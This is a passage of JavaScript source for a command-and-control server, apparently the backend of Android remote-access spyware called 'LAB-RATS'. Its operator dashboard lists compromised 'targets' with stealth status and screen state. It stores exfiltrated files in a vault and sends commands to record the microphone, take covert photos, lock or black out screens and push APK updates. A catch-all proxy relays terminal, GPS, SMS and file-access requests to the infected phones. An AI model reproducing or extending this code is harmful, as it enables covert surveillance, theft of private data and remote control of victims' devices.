            const filePath = path.join(UPLOADS_DIR, item.filename);
            try { if (fs.existsSync(filePath)) fs.unlinkSync(filePath); } catch (e) {}
            exfiltratedFiles.splice(idx, 1);
            saveData();
            console.log(`[EXFIL DELETED] Removed file ${item.filename}`);
            return res.json({ success: true });
        }
        res.status(404).json({ success: false, error: 'File not found' });
    } catch (e) {
        res.status(500).json({ success: false, error: e.message });
    }
});

// Device Rename / Alias API Endpoint
app.post('/api/rename-device', (req, res) => {
    try {
        const { deviceId, alias } = req.body || {};
        if (deviceId && devices.has(deviceId)) {
            const dev = devices.get(deviceId);
            dev.alias = (alias || '').trim();
            devices.set(deviceId, dev);
            saveData();
            console.log(`[ALIAS UPDATED] Device ${deviceId} renamed to "${dev.alias}"`);
            return res.json({ success: true, alias: dev.alias });
        }
        res.status(400).json({ success: false, error: 'Device not found' });
    } catch (e) {
        res.status(500).json({ success: false, error: e.message });
    }
});

// Route Handler for Render C2 Dashboard Navigation
app.get(['/c2-dashboard', '/c2-home', '/render-c2'], (req, res) => {
    return res.redirect('/');
});

// GET / serves Operator Dashboard HTML or handles GET check-ins
app.get('/', (req, res) => {
    if (req.query && (req.query.ip || req.query.device || req.query.model || req.query.deviceId)) {
        return handleCheckin(req, res);
    }

    syncUploadsDirectory();

    const deviceList = Array.from(devices.values());
    const onlineCount = deviceList.filter(d => (Date.now() - new Date(d.lastSeen || 0).getTime()) / 1000 < 45).length;

    const renderScreenStateBadge = (state) => {
        if (state === 'UNLOCKED') {
            return '<span style="color:var(--neon-green); font-weight:bold; display:inline-flex; align-items:center; gap:5px;" title="Screen On &amp; Unlocked"><span style="display:inline-block; width:7px; height:7px; border-radius:50%; background:var(--neon-green); box-shadow:0 0 6px var(--neon-green);"></span>UNLOCKED (IN USE)</span>';
        }
        if (state === 'LOCKED') {
            return '<span style="color:var(--neon-yellow); font-weight:bold; display:inline-flex; align-items:center; gap:5px;" title="Screen On (Lockscreen)"><span style="display:inline-block; width:7px; height:7px; border-radius:50%; background:var(--neon-yellow); box-shadow:0 0 6px var(--neon-yellow);"></span>LOCKED</span>';
        }
        if (state === 'OFF') {
            return '<span style="color:#8b949e; font-weight:bold; display:inline-flex; align-items:center; gap:5px;" title="Screen Off / Asleep"><span style="display:inline-block; width:7px; height:7px; border-radius:50%; background:#8b949e;"></span>SCREEN OFF</span>';
        }
        return '<span style="color:#666; font-weight:bold;">UNKNOWN</span>';
    };

    let devicesHtml = deviceList.length === 0 ?
        '<tr><td colspan="10" style="text-align: center; color: #888; padding: 20px;">NO ACTIVE TARGETS CONNECTED</td></tr>' :
        deviceList.map(d => {
            const displayName = (d.alias && d.alias.trim()) ? d.alias.trim() : (d.brand || d.deviceId || 'samsung');
            const subName = (d.alias && d.alias.trim()) ? ` (${d.brand || ''})` : '';

            const ageSec = (Date.now() - new Date(d.lastSeen || 0).getTime()) / 1000;
            let statusBadge = '';
            if (ageSec < 45) {
                statusBadge = '<span style="color:var(--neon-green); font-weight:bold; display:inline-flex; align-items:center; gap:5px;"><span style="display:inline-block; width:7px; height:7px; border-radius:50%; background:var(--neon-green); box-shadow:0 0 6px var(--neon-green);"></span>ONLINE</span>';
            } else if (ageSec < 300) {
                statusBadge = '<span style="color:var(--neon-yellow); font-weight:bold; display:inline-flex; align-items:center; gap:5px;"><span style="display:inline-block; width:7px; height:7px; border-radius:50%; background:var(--neon-yellow); box-shadow:0 0 6px var(--neon-yellow);"></span>IDLE</span>';
            } else {
                statusBadge = '<span style="color:var(--danger); font-weight:bold; display:inline-flex; align-items:center; gap:5px;"><span style="display:inline-block; width:7px; height:7px; border-radius:50%; background:var(--danger); box-shadow:0 0 6px var(--danger);"></span>OFFLINE</span>';
            }

            const isAnyActive = d.blackout || d.locked || d.flashlight || d.recording;
            const dropdownGreenLight = isAnyActive ?
                '<span style="display:inline-block; width:10px; height:10px; border-radius:50%; background:var(--neon-green); box-shadow:0 0 10px var(--neon-green), 0 0 20px var(--neon-green);" title="Action Active / Running"></span>' :
                '';

            const rawIp = d.ip || 'N/A';
            const port = d.port || '9191';
            const formattedEndpoint = rawIp.includes(':')
                ? `<span style="white-space: nowrap !important; font-family: monospace;">[${rawIp}]:${port}</span>`
                : `<span style="white-space: nowrap !important; font-family: monospace;">${rawIp}:${port}</span>`;

            return `
            <tr data-device-id="${d.deviceId}">
                <td style="font-family: monospace; color: var(--neon-cyan); white-space: nowrap !important; vertical-align: middle;">
                    <div style="display: inline-flex; align-items: center; gap: 5px; vertical-align: middle;">
                        <span onclick="renameDevice('${d.deviceId}', '${(d.alias || '').replace(/'/g, "\\'")}')" style="cursor:pointer; font-size:0.6rem; opacity:0.75; transition:opacity 0.2s; line-height:1; user-select:none;" onmouseover="this.style.opacity=1" onmouseout="this.style.opacity=0.75" title="Rename Target">✏️</span>
                        <span>${displayName}</span><span style="color:#666; font-size:0.68rem;">${subName}</span>
                    </div>
                </td>
                <td style="vertical-align: middle; white-space: nowrap !important;">${d.model || 'SM-F731W'}</td>
                <td style="vertical-align: middle; white-space: nowrap !important;">Android ${d.os || '16'}</td>
                <td class="c2-battery" style="vertical-align: middle; white-space: nowrap !important;">${d.battery || '100%'}</td>
                <td style="font-family: monospace; color: var(--neon-green); vertical-align: middle; white-space: nowrap !important;">${formattedEndpoint}</td>
                <td class="c2-status" style="vertical-align: middle;">${statusBadge}</td>
                <td class="c2-display" style="vertical-align: middle;">${renderScreenStateBadge(d.screenState)}</td>
                <td style="vertical-align: middle;">${d.stealth ? '<span style="color:var(--neon-orange)">STEALTH</span>' : '<span style="color:var(--neon-green)">NORMAL</span>'}</td>
                <td class="c2-last-seen" data-ts="${d.lastSeen || ''}" style="font-size: 0.72rem; color: #aaa; vertical-align: middle;">${formatTime(d.lastSeen)}</td>
                <td style="vertical-align: middle; white-space: nowrap;">
                    <div style="display: inline-flex; align-items: center; gap: 8px;">
                        <a href="/proxy/?deviceId=${encodeURIComponent(d.deviceId)}" style="background: var(--neon-cyan); color: #000; padding: 5px 10px; border-radius: 6px; text-decoration: none; font-weight: bold; font-size: 0.65rem; display: inline-block;">CONNECT</a>
                        <select onchange="dispatchQuickCommand('${d.deviceId}', this.value); this.selectedIndex=0;" style="background: rgba(0,242,255,0.08) !important; color: var(--neon-cyan) !important; border: 1px solid var(--neon-cyan) !important; font-size: 0.65rem !important; padding: 4px 6px !important; border-radius: 6px !important; cursor: pointer; outline: none; width: auto !important; height: auto !important;">
                            <option value="" disabled selected>⚡ ACTIONS</option>
                            <option value="mic">🎙️ Record Mic (60s)</option>
                            <option value="flashlight">🔦 Toggle Flashlight</option>
                            <option value="blackout">🕶️ Toggle Blackout</option>
                            <option value="lock">🔒 Toggle Lock</option>
                            <option value="volume">🔊 Max Vol + Vibrate</option>
                            <option value="photo">📷 Quick Photo (Rear)</option>
                            <option value="ota">🔄 Push OTA Update</option>
                        </select>
                        ${dropdownGreenLight}
                    </div>
                </td>
            </tr>
            `;
        }).join('');

    let exfilHtml = exfiltratedFiles.length === 0 ?
        '<tr><td colspan="5" style="text-align: center; color: #888; padding: 20px;">NO EXFILTRATED DATA RECEIVED YET</td></tr>' :
        exfiltratedFiles.map(f => {
            const devObj = devices.get(f.deviceId);
            const devLabel = devObj ? ((devObj.alias && devObj.alias.trim()) ? devObj.alias.trim() : (devObj.brand || f.deviceId)) : f.deviceId;
            const durText = f.duration ? ` &bull; DUR: ${f.duration}` : '';
            return `
            <tr>
                <td style="font-family: monospace; color: var(--neon-cyan); vertical-align: middle;">
                    <div>${f.originalName}</div>
                    <div class="c2-timestamp" data-ts="${f.timestamp}" style="font-size: 0.62rem; color: var(--neon-green); opacity: 0.85; margin-top: 2px;">${f.timestamp}</div>
                </td>
                <td style="vertical-align: middle; color: #aaa;">${devLabel}</td>
                <td style="vertical-align: middle; font-family: monospace;">${formatFileSize(f.size)}</td>
                <td class="c2-timestamp" data-ts="${f.timestamp}" style="font-size: 0.68rem; color: #aaa; vertical-align: middle;">${f.timestamp}</td>
                <td style="vertical-align: middle; white-space: nowrap;">
                    <div style="display: inline-flex; align-items: center; gap: 6px;">
                        <a href="/c2/downloads/${f.filename}" download="${f.originalName}" style="background: var(--neon-green); color: #000; padding: 5px 12px; border-radius: 6px; text-decoration: none; font-weight: bold; font-size: 0.65rem; display: inline-block;">DOWNLOAD</a>
                        <button onclick="deleteExfil('${f.id}')" style="background: rgba(255,49,49,0.15) !important; border: 1px solid var(--danger) !important; color: var(--danger) !important; padding: 5px 12px !important; border-radius: 6px !important; font-weight: bold !important; font-size: 0.65rem !important; cursor: pointer; outline: none; margin: 0 !important; width: auto !important; height: auto !important; display: inline-block !important;">DELETE</button>
                    </div>
                </td>
            </tr>
            `;
        }).join('');

    const html = `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>LAB-RATS | C2 COMMAND RELAY</title>
    <link href="https://fonts.googleapis.com/css2?family=Aldrich&family=JetBrains+Mono:wght@400;700&family=Orbitron:wght@400;700;900&display=swap" rel="stylesheet">
    <link rel="stylesheet" href="/c2/style.css?v=${Date.now()}">
    <style>
        .c2-header-img {
            width: 59.8% !important;
            max-width: 656px !important;
            height: auto !important;
            margin-top: 0px !important;
            margin-bottom: 20px !important;
            margin-left: auto !important;
            margin-right: auto !important;
            display: block !important;
            transform: scale(1.10, 1.03) !important;
            object-fit: contain !important;
            position: relative !important;
            top: 0 !important;
        }
        @media (max-width: 768px) {
            .container { padding-top: 15px !important; }
            .header { width: 100% !important; margin: 0 auto !important; padding: 0 !important; }
            .c2-header-img, .header img { transform: none !important; width: 98% !important; max-width: 470px !important; height: auto !important; margin: -10px auto 5px auto !important; display: block !important; }
            .header div { margin-top: 0px !important; font-size: 0.55rem !important; letter-spacing: 1px !important; }
            .nav { margin-top: 10px !important; }
            .card { margin-top: 10px !important; }
        }
        @media (min-width: 1024px) { body { zoom: 0.9; } }
        .container { max-width: 1400px !important; width: 95% !important; margin: 0 auto !important; }
        .card { padding: 22px !important; overflow: visible !important; width: 100% !important; }
        table { width: 100% !important; border-collapse: separate !important; border-spacing: 0 6px !important; table-layout: auto !important; }
        th { padding: 10px 10px !important; color: var(--neon-cyan) !important; font-family: 'Orbitron', sans-serif !important; font-size: 0.78rem !important; letter-spacing: 1px !important; text-transform: uppercase !important; white-space: nowrap !important; vertical-align: middle !important; }
        td { padding: 10px 10px !important; font-size: 0.78rem !important; white-space: nowrap !important; vertical-align: middle !important; }
    </style>
</head>
<body>
    <div class="container" style="padding-top: 2cm !important;">
        <div class="header" style="text-align:center; padding-top: 0px !important; margin-bottom: 0;">
            <img src="/c2/header_dashboard_v160.png?v=${Date.now()}" class="c2-header-img" alt="LAB-RATS Header">
            <div style="font-size: 0.6rem; color: var(--neon-cyan); letter-spacing: 3px; text-transform: uppercase; margin-top: 0px; margin-bottom: 8px; text-align: center;">SYSTEM STATUS: <span style="color:#39ff14;">ONLINE</span> &nbsp;//&nbsp; ACTIVE TARGETS: <span id="c2-active-targets-count" style="color:#00f2ff; font-weight:bold;">${onlineCount} / ${deviceList.length}</span> &nbsp;//&nbsp; TIMEZONE: <span id="c2-tz-display" style="color:#ffff00;">${getLocalTimezoneDisplay()}</span></div>
            <script>try { const tz = Intl.DateTimeFormat().resolvedOptions().timeZone; if (tz) { const el = document.getElementById('c2-tz-display'); if (el) el.textContent = tz; } } catch(e) {}</script>
        </div>

        <div class="card" style="margin-top: 0px !important; border-left: 3px solid var(--neon-cyan); padding-bottom: 20px !important; margin-bottom: 25px !important;">
            <h2 style="text-align: center; color: var(--neon-cyan); margin-bottom: 20px;">CONNECTED_TARGETS</h2>
            <div style="width: 100%; overflow-x: auto; margin-bottom: 15px;">
                <table>
                    <thead>
                        <tr>
                            <th>DEVICE ID</th>
                            <th>MODEL</th>
                            <th>OS VERSION</th>
                            <th>BATTERY</th>
                            <th>ENDPOINT IP</th>
                            <th>STATUS</th>
                            <th>DISPLAY</th>
                            <th>PROFILE</th>
                            <th>LAST CHECK-IN</th>
                            <th>ACTION</th>
                        </tr>
                    </thead>
                    <tbody>
                        ${devicesHtml}
                    </tbody>
                </table>
            </div>
            <div style="text-align: center; margin-top: 15px; margin-bottom: 10px; clear: both; width: 100%;">
                <button class="btn btn-small" onclick="location.reload()" style="background: #000 !important; border-color: var(--neon-green) !important; color: var(--neon-green) !important; padding: 10px 25px !important; font-size: 0.75rem !important; display: inline-block !important; margin: 0 auto !important; border-radius: 12px !important; font-weight: bold !important; width: auto !important; max-width: none !important; height: auto !important; position: relative !important; z-index: 10 !important;">REFRESH TARGETS</button>
            </div>
        </div>

        <!-- EXFILTRATED DATA VAULT CARD -->
        <div class="card" style="margin-top: 25px; border-left: 3px solid var(--neon-cyan);">
            <div style="text-align: center; margin-bottom: 20px;">
                <h2 style="margin: 0 auto 5px auto; color: var(--neon-cyan); text-align: center;">EXFILTRATED_DATA_VAULT</h2>
                <span style="font-size: 0.7rem; color: #aaa; display: block; text-align: center;">TOTAL PAYLOADS: <b style="color: var(--neon-green);">${exfiltratedFiles.length}</b></span>
            </div>
            <div style="width: 100%;">
                <table>
                    <thead>
                        <tr>
                            <th>FILE NAME</th>
                            <th>TARGET DEVICE</th>
                            <th>FILE SIZE</th>
                            <th>TIMESTAMP</th>
                            <th>ACTION</th>
                        </tr>
                    </thead>
                    <tbody>
                        ${exfilHtml}
                    </tbody>
                </table>
            </div>
            <div style="text-align: center; margin-top: 20px;">
                <button class="btn" onclick="location.reload()" style="padding: 10px 30px; font-size: 0.75rem; display: inline-block; margin: 0 auto;">REFRESH VAULT</button>
            </div>
        </div>

        <!-- OTA UPDATE SERVER CARD -->
        <div class="card" style="margin-top: 25px; border-left: 3px solid var(--neon-green);">
            <div style="text-align: center; margin-bottom: 18px;">
                <h2 style="margin: 0 auto 5px auto; color: var(--neon-green); text-align: center;">OTA_APK_UPDATE_SERVER</h2>
                <span style="font-size: 0.7rem; color: #aaa; display: block;">ACTIVE OTA VERSION CODE: <b id="ota-cur-ver" style="color: var(--neon-cyan);">${getOtaConfig().versionCode || 'NONE'}</b> &nbsp;//&nbsp; URL: <span id="ota-cur-url" style="color: #fff;">${getOtaConfig().apkUrl || 'NOT_CONFIGURED'}</span></span>
            </div>
            <div style="display: grid; grid-template-columns: repeat(auto-fit, minmax(220px, 1fr)); gap: 12px; margin-bottom: 12px;">
                <input id="ota-version-code" type="number" placeholder="New versionCode (e.g. 624)" value="${getOtaConfig().versionCode ? getOtaConfig().versionCode + 1 : 624}" style="padding: 10px; background: #000; border: 1px solid rgba(0,242,255,0.35); color: #fff; border-radius: 8px; font-family: monospace;">
                <input id="ota-apk-url" type="text" placeholder="Direct APK URL (GitHub Release / Catbox)" value="${getOtaConfig().apkUrl || ''}" style="padding: 10px; background: #000; border: 1px solid rgba(0,242,255,0.35); color: #fff; border-radius: 8px; font-family: monospace;">
            </div>
            <div style="display: flex; gap: 12px; flex-wrap: wrap; align-items: center; justify-content: center;">
                <button class="btn btn-small" onclick="saveOtaUrlConfig()" style="border-color: var(--neon-cyan) !important; color: var(--neon-cyan) !important; padding: 10px 20px !important; width: auto !important; margin: 0 !important;">SAVE OTA URL</button>
                <input id="ota-apk-file" type="file" accept=".apk" style="color: #ccc; font-size: 0.72rem; font-family: monospace;">
                <button class="btn btn-small" onclick="uploadOtaApk()" style="border-color: var(--neon-green) !important; color: var(--neon-green) !important; padding: 10px 20px !important; width: auto !important; margin: 0 !important;">UPLOAD &amp; PUBLISH APK</button>
            </div>
        </div>

        <!-- FOOTER CARD -->
        <div class="card footer-card" style="text-align: center; color: var(--neon-cyan); font-size: 0.7rem; margin-top: 50px; margin-bottom: 25px; font-family: 'Orbitron', sans-serif; letter-spacing: 1px; line-height: 1.5; padding: 18px 20px;">
            &copy;K4N3CO.LABS 2026 &nbsp;//&nbsp; "The one's who MIND don't matter... The one's who MATTER don't mind..." &nbsp;//&nbsp; Push the Limits
        </div>
    </div>
    <script>
    function showToast(e, t = "info") {
      let o = document.getElementById("c2-toast");
      if (!o) {
        o = document.createElement("div");
        o.id = "c2-toast";
        o.style.cssText = "position: fixed; bottom: 15%; left: 50%; transform: translateX(-50%); background: rgba(15,15,25,0.98); border: 1px solid var(--neon-cyan); color: #fff; padding: 16px 32px; border-radius: 12px; z-index: 10000; font-size: 0.9rem; text-align: center; min-width: 320px; box-shadow: 0 20px 60px rgba(0,0,0,0.9), 0 0 20px rgba(0,242,255,0.1); transition: all 0.5s cubic-bezier(0.175, 0.885, 0.32, 1.275); opacity: 0; display: none; font-family: Orbitron, sans-serif; letter-spacing: 1px;";
        document.body.appendChild(o);
      }
      o.style.borderColor = (t === "error") ? "var(--danger)" : "var(--neon-cyan)";
      o.innerHTML = e;
      o.style.display = "block";
      setTimeout(() => {
        o.style.opacity = "1";
        o.style.bottom = "20%";
      }, 10);
      setTimeout(() => {
        o.style.opacity = "0";
        o.style.bottom = "15%";
        setTimeout(() => o.style.display = "none", 300);
      }, 3800);
    }

    function renameDevice(deviceId, currentAlias) {
        const newName = prompt('Enter custom name/alias for target device:', currentAlias || '');
        if (newName !== null) {
            fetch('/api/rename-device', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ deviceId: deviceId, alias: newName.trim() })
            })
            .then(r => r.json())
            .then(data => {
                if (data.success) {
                    showToast("DEVICE_RENAMED");
                    setTimeout(() => location.reload(), 800);
                } else {
                    showToast('Failed to update name: ' + (data.error || 'Unknown error'), "error");
                }
            })
            .catch(err => showToast('Network error updating device name.', "error"));
        }
    }

    function dispatchQuickCommand(deviceId, action) {
        if (!action) return;

        let path = '/';
        let label = '';

        if (action === 'mic') {
            path = '/audio/mic/start?duration=60';
            label = 'Record Mic (60s)';
        } else if (action === 'flashlight') {
            path = '/device/flashlight';
            label = 'Toggle Flashlight';
        } else if (action === 'blackout') {
            path = '/ghost/interact?action=blackout';
            label = 'Toggle Blackout';
        } else if (action === 'lock') {
            path = '/ghost/lock';
            label = 'Toggle System Lock';
        } else if (action === 'volume') {
            path = '/device/max-volume';
            label = 'Max Volume & Alarm';
        } else if (action === 'photo') {
            path = '/camera/photo?cam=0';
            label = 'Quick Photo (Rear)';
        } else if (action === 'ota') {
            path = '/ghost/ota-check';
            label = 'Push OTA Update';
        }

        const fullUrl = '/proxy' + path + (path.includes('?') ? '&' : '?') + 'deviceId=' + encodeURIComponent(deviceId);
        fetch(fullUrl)
            .then(r => {
                if (r.ok) {
                    showToast('[DISPATCH_SUCCESS] Command "' + label + '" executed.');
                    setTimeout(() => location.reload(), 2000);
                } else {
                    showToast('Dispatch failed (Status ' + r.status + ')', 'error');
                }
            })
            .catch(err => showToast('Network error dispatching command.', 'error'));
    }

    function saveOtaUrlConfig() {
        const versionCode = parseInt(document.getElementById('ota-version-code').value || '0', 10);
        const apkUrl = (document.getElementById('ota-apk-url').value || '').trim();
        if (!versionCode || !apkUrl) return showToast('Enter versionCode and APK URL', 'error');
        fetch('/api/ota/config', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ versionCode, apkUrl })
        })
        .then(r => r.json())
        .then(d => {
            if (d.success) {
                showToast('OTA_CONFIG_SAVED');
                setTimeout(() => location.reload(), 700);
            } else {
                showToast(d.error || 'Save failed', 'error');
            }
        })
        .catch(() => showToast('Network error saving OTA config', 'error'));
    }

    async function uploadOtaApk() {
        const fileInput = document.getElementById('ota-apk-file');
        const versionCode = parseInt(document.getElementById('ota-version-code').value || '0', 10);
        if (!versionCode) return showToast('Enter new versionCode first', 'error');
        if (!fileInput || !fileInput.files || !fileInput.files[0]) return showToast('Select signed .apk file first', 'error');
        showToast('UPLOADING_OTA_APK...');
        try {
            const buf = await fileInput.files[0].arrayBuffer();
            const r = await fetch('/api/ota/upload?versionCode=' + encodeURIComponent(versionCode), {
                method: 'POST',
                headers: { 'Content-Type': 'application/octet-stream' },
                body: buf
            });
            const d = await r.json();
            if (d.success) {
                showToast('OTA_APK_PUBLISHED');
                setTimeout(() => location.reload(), 800);
            } else {
                showToast(d.error || 'Upload failed', 'error');
            }
        } catch (e) {
            showToast('Upload error', 'error');
        }
    }

    function deleteExfil(id) {
        if (confirm('Permanently delete this exfiltrated payload file from C2 Vault?')) {
            fetch('/api/delete-exfil', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ id })
            })
            .then(r => r.json())
            .then(data => {
                if (data.success) {
                    showToast("PAYLOAD_DELETED");
                    setTimeout(() => location.reload(), 800);
                } else {
                    showToast('Failed to delete file: ' + (data.error || 'Unknown error'), "error");
                }
            })
            .catch(err => showToast('Network error deleting file.', "error"));
        }
    }

    function formatStatusBadgeClient(status) {
        if (status === 'ONLINE') {
            return '<span style="color:var(--neon-green); font-weight:bold; display:inline-flex; align-items:center; gap:5px;"><span style="display:inline-block; width:7px; height:7px; border-radius:50%; background:var(--neon-green); box-shadow:0 0 6px var(--neon-green);"></span>ONLINE</span>';
        }
        if (status === 'IDLE') {
            return '<span style="color:var(--neon-yellow); font-weight:bold; display:inline-flex; align-items:center; gap:5px;"><span style="display:inline-block; width:7px; height:7px; border-radius:50%; background:var(--neon-yellow); box-shadow:0 0 6px var(--neon-yellow);"></span>IDLE</span>';
        }
        return '<span style="color:var(--danger); font-weight:bold; display:inline-flex; align-items:center; gap:5px;"><span style="display:inline-block; width:7px; height:7px; border-radius:50%; background:var(--danger); box-shadow:0 0 6px var(--danger);"></span>OFFLINE</span>';
    }

    function formatDisplayBadgeClient(state) {
        if (state === 'UNLOCKED') {
            return '<span style="color:var(--neon-green); font-weight:bold; display:inline-flex; align-items:center; gap:5px;" title="Screen On &amp; Unlocked"><span style="display:inline-block; width:7px; height:7px; border-radius:50%; background:var(--neon-green); box-shadow:0 0 6px var(--neon-green);"></span>UNLOCKED (IN USE)</span>';
        }
        if (state === 'LOCKED') {
            return '<span style="color:var(--neon-yellow); font-weight:bold; display:inline-flex; align-items:center; gap:5px;" title="Screen On (Lockscreen)"><span style="display:inline-block; width:7px; height:7px; border-radius:50%; background:var(--neon-yellow); box-shadow:0 0 6px var(--neon-yellow);"></span>LOCKED</span>';
        }
        if (state === 'OFF') {
            return '<span style="color:#8b949e; font-weight:bold; display:inline-flex; align-items:center; gap:5px;" title="Screen Off / Asleep"><span style="display:inline-block; width:7px; height:7px; border-radius:50%; background:#8b949e;"></span>SCREEN OFF</span>';
        }
        return '<span style="color:#666; font-weight:bold;">UNKNOWN</span>';
    }

    async function pollLiveTargets() {
        if (document.hidden) return;
        try {
            const res = await fetch('/api/devices', { cache: 'no-store' });
            if (!res.ok) return;
            const data = await res.json();
            if (!data || !data.success) return;
            const countEl = document.getElementById('c2-active-targets-count');
            if (countEl) countEl.textContent = data.onlineCount + ' / ' + data.totalCount;
            (data.devices || []).forEach(d => {
                const row = document.querySelector('tr[data-device-id="' + CSS.escape(d.deviceId) + '"]');
                if (!row) return;
                const statusCell = row.querySelector('.c2-status');
                const displayCell = row.querySelector('.c2-display');
                const batteryCell = row.querySelector('.c2-battery');
                const seenCell = row.querySelector('.c2-last-seen');
                if (statusCell) statusCell.innerHTML = formatStatusBadgeClient(d.status);
                if (displayCell) displayCell.innerHTML = formatDisplayBadgeClient(d.screenState);
                if (batteryCell && d.battery) batteryCell.textContent = d.battery;
                if (seenCell) {
                    if (d.lastSeen) seenCell.setAttribute('data-ts', d.lastSeen);
                    if (d.lastSeenFormatted) seenCell.textContent = d.lastSeenFormatted;
                }
            });
        } catch (e) {}
    }
    setInterval(pollLiveTargets, 4000);
    </script>
    <script src="/c2/script.js?v=${Date.now()}"></script>
</body>
</html>`;

    res.send(html);
});

app.get('/api/devices', (req, res) => {
    const list = Array.from(devices.values()).map(d => {
        const ageSec = (Date.now() - new Date(d.lastSeen || 0).getTime()) / 1000;
        const status = ageSec < 45 ? 'ONLINE' : (ageSec < 300 ? 'IDLE' : 'OFFLINE');
        return {
            deviceId: d.deviceId,
            battery: d.battery || '100%',
            status,
            screenState: d.screenState || 'UNKNOWN',
            lastSeen: d.lastSeen || '',
            lastSeenFormatted: formatTime(d.lastSeen)
        };
    });
    const onlineCount = list.filter(d => d.status === 'ONLINE').length;
    res.json({ success: true, onlineCount, totalCount: list.length, devices: list });
});

// Catch-All Device Proxy Handler (Proxies all module tabs: /terminal, /ghost, /camera, /gps, /files, /sms, etc.)
app.all('*', (req, res) => {
    if (req.path === '/favicon.ico') return res.status(404).end();

    let deviceId = req.query.deviceId || getCookie(req.headers.cookie, 'c2_target_device') || lastActiveDeviceId;

    // Fallback: Pick the most recently active checked-in device
    if (!deviceId && devices.size > 0) {
        let latestDevice = null;
        let latestTime = 0;
        for (const [id, dev] of devices.entries()) {
            const t = new Date(dev.lastSeen || 0).getTime();
            if (t > latestTime) {
                latestTime = t;
                latestDevice = id;
            }
        }
        deviceId = latestDevice || Array.from(devices.keys())[0];
    }

    if (!deviceId) deviceId = 'samsung';

    if (deviceId) {
        lastActiveDeviceId = deviceId;
        res.setHeader('Set-Cookie', `c2_target_device=${encodeURIComponent(deviceId)}; Path=/; SameSite=Lax`);
    }

    if (!devices.has(deviceId)) {
        devices.set(deviceId, { deviceId, brand: 'samsung', model: 'SM-F731W', ip: '127.0.0.1', port: 9191, stealth: true, lastSeen: new Date().toISOString() });
        saveData();
    }

    const requestId = Math.random().toString(36).substring(7);
    let relayPath = req.originalUrl.replace('/proxy', '') || '/';
    if (!relayPath.startsWith('/')) relayPath = '/' + relayPath;

    pendingResponses.set(requestId, { res, path: relayPath, deviceId });

    let requestBody = '';
    let bodyEncoding = '';
    const contentType = req.headers['content-type'] || '';
    if (req.method === 'POST' || req.method === 'PUT' || req.method === 'PATCH') {
        if (Buffer.isBuffer(req.body)) {
            requestBody = req.body.toString('base64');
            bodyEncoding = 'base64';
        } else if (typeof req.body === 'string') {
            requestBody = req.body;
        } else if (req.body && typeof req.body === 'object') {
            if (contentType.includes('application/json')) {
                requestBody = JSON.stringify(req.body);
            } else {
                requestBody = new URLSearchParams(req.body).toString();
            }
        }
    }

    const cmdObj = {
        type: 'request',
        id: requestId,
        method: req.method,
        path: relayPath,
        cookie: req.headers.cookie || '',
        clientIp: req.ip || '',
        body: requestBody,
        bodyEncoding: bodyEncoding,
        contentType: contentType || 'application/x-www-form-urlencoded'
    };

    dispatchCommand(deviceId, cmdObj);

    setTimeout(() => {
        if (pendingResponses.has(requestId)) {
            pendingResponses.delete(requestId);
            if (!res.headersSent) res.status(504).send('<!DOCTYPE html><html><body style="background:#02080d;color:#ff3131;font-family:monospace;padding:40px;text-align:center;"><h2>TUNNEL_GATEWAY_TIMEOUT</h2><p>Device is offline or not polling.</p></body></html>');
        }
    }, 25000);
});

const http = require('http');
const WebSocket = require('ws');

const server = http.createServer(app);
const wss = new WebSocket.Server({ server, path: '/ws' });

// 25s Ping/Pong Keep-Alive Interval to prevent Render / Railway / Fly.io proxy timeouts
const wsKeepAliveInterval = setInterval(() => {
    wss.clients.forEach(ws => {
        if (ws.isAlive === false) return ws.terminate();
        ws.isAlive = false;
        ws.ping();
    });
}, 25000);

wss.on('connection', (ws) => {
    ws.isAlive = true;
    ws.on('pong', () => { ws.isAlive = true; });
});

wss.on('close', () => {
    clearInterval(wsKeepAliveInterval);
});

server.listen(PORT, '0.0.0.0', () => {
    console.log(`[LAB-RATS C2 BACKEND] Listening on port ${PORT}`);
});
